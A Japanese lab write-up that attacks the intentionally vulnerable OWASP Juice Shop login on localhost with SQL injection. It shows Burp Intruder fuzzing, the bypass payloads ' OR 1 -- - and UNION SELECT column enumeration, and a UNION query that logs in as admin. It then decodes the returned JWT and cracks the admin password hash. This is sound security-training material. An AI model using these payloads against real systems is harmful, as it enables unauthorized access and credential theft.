# SQL Injection 調査メモ：JuiceShop 認証バイパスからデータ奪取まで

## 1️⃣ 初期調査

① JuiceShop（[http://localhost:3000/#/login](http://localhost:3000/#/login)）からログインリクエストを送信する。

<div align="center">
  <img src="..\image/SQLi_login-request.png" alt="" width="80%">
</div>

② BurpSuite の Proxy から、対象リクエストをRepeater と Intruder に送信。

<div align="center">
  <img src="..\image/SQLi_send-Repeater.png" alt="" width="80%">
</div>

---

## 2️⃣ 脆弱性の検知

Intruder から Email パラメータに $ を付与し、Payloads を実行。

使用リスト：https://github.com/payloadbox/sql-injection-payload-list

結果：401(Unauthorized)500(Internal Server Error)のみが返却される。

<div align="center">
  <img src="..\image/SQLi_intruder.png" alt="" width="80%">
</div>

仮説：200 OK が出ないのは異常？Burp の URL エンコードがサーバー側の期待する JSON 形式を壊している可能性？

再検証：`url-encode these characters`のチェックを外し、再度 Payloads を実行

結果：`' OR 1 -- -` `'=0--+`で Status 200 を確認。

補足：JSON形式のリクエストでは"や{}が含まれ、BurpがこれらをURLエンコード（"を%22)するとサーバ側が正しいJSONではないと判断しエラーが返されると推測。

<div align="center">
  <img src="..\image/SQLi_Payload-result.png" alt="" width="80%">
</div>

---

## 3️⃣ クエリのカラム数の割り出し

① 数値指定による検証：`' UNION SELECT 1,2,3...10-- -`でPayloadsを回す → すべて 500 エラー

仮説：カラム数が一致していない、またはデータ型の不一致  

---

② NULL スキャン：型エラー回避のため NULL を使用 → すべて 500 エラー
```
' UNION SELECT NULL-- -  
' UNION SELECT NULL,NULL-- -  
' UNION SELECT NULL,NULL,NULL-- -  
' UNION SELECT NULL,NULL,NULL,NULL-- -  
' UNION SELECT NULL,NULL,NULL,NULL,NULL-- -  
' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL-- -  
' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL-- -  
' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- -  
' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- -  
' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- -
```
---

③ 範囲拡大（最大30カラム）

<div align="center">
  <img src="..\image/SQLi_payload-Null.png" alt="" width="80%">
</div>

結果：カラム数 13 のときに 401 が返却された。

・500：カラム数が合わず、SQL が壊れている（構文エラー）  
・401：SQL は成立したが、UNION で追加した NULL データではログイン判定を通過できなかった（論理エラー）

結論：バックエンドが要求するカラム数は13個だと推測。

---

メモ  

このPayloadsはstatus 200 を出すことが目的ではなく参照しているSQLのカラム数を特定するためのもの。

参照しているテーブル（ここではUsers）のすべて*を参照しているのかそれともカラムを指定して参照しているのかがわからないためカラム数を特定する必要があった。

結果13個（おそらくすべてのカラムを参照している）だったため、Usersテーブルから*参照していると予想できた（もしカラムを指定している場合 * ではうまくいかない）

ユーザー情報がUsersテーブルにあるという確証はないため本来であればテーブル名をPayloadsで割り出す。

---

## 4️⃣ 管理者データの奪取

要求されるカラム数が 13 のため、実在するテーブルから情報を引き出す。

仮説：ログイン用テーブルは Users で、SELECT * (全参照)により 13 カラムを取得している。

実行：`' UNION SELECT * FROM Users WHERE id = 1 -- -`

結果：Status 200。ログインに成功。

<div align="center">
  <img src="..\image/SQLi_UNION-result.png" alt="" width="80%">
</div>

補足：`' OR 1 -- -`などでログイン後も同じ操作ができるが、ログインしたユーザーが管理者ではない場合ユーザーの選択ができないため、idで絞れるようにWHERE句を使用。

Q： 今回は全参照だったが、カラムを指定している場合どうすればいい？

A：Payloadsを回すかsqlite_master（または information_schema）を UNION して、テーブル設計図を盗み、正確なカラム名を把握する。

---

## 5️⃣ データの解読

・サーバーがログイン成功の証として発行したトークン。
```
eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJzdGF0dXMiOiJzdWNjZXNzIiwiZGF0YSI6eyJpZCI6MSwidXNlcm5hbWUiOiIiLCJlbWFpbCI6ImFkbWluQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiIwMTkyMDIzYTdiYmQ3MzI1MDUxNmYwNjlkZjE4YjUwMCIsInJvbGUiOiJhZG1pbiIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHRBZG1pbi5wbmciLCJ0b3RwU2VjcmV0IjoiIiwiaXNBY3RpdmUiOnRydWUsImNyZWF0ZWRBdCI6IjIwMjUtMTEtMTQgMTU6MDg6MzkuMTkxICswMDowMCIsInVwZGF0ZWRBdCI6IjIwMjUtMTEtMTQgMTU6MDg6MzkuMTkxICswMDowMCIsImRlbGV0ZWRBdCI6bnVsbH0sImlhdCI6MTc2NjQ4NjIzM30.RHdUlSxeQFoM0YW7xItEsJBLCrULHB92ZcT697Tevftv-8OGxI1h9nF0IE9vftAMauZpAkXyLuZkTxt2jL9AS9AHiYPcIQdoHaRQymAIsCn77YpvYhHchKoQVWMinyoKDpWNKmBY5dpaO6CHaKHQjeEBRnppbqBN-tLpqC_Aswo
```

・Base64 でエンコードされているためデコードが必要。

使用ツール：https://tool-taro.com/base64_decode/

<div align="center">
  <img src="..\image/SQLi_base64-decode.png" alt="" width="80%">
</div>

ハッシュ：`0192023a7bbd73250516f069df18b500`

・ハッシュから平文を特定する必要がある。

使用ツール：https://crackstation.net/

<div align="center">
  <img src="..\image/SQLi_crackstation.png" alt="" width="80%">
</div>

結果：ユーザー名が`admin@juice-sh.op`パスワードが`admin123`であることを確認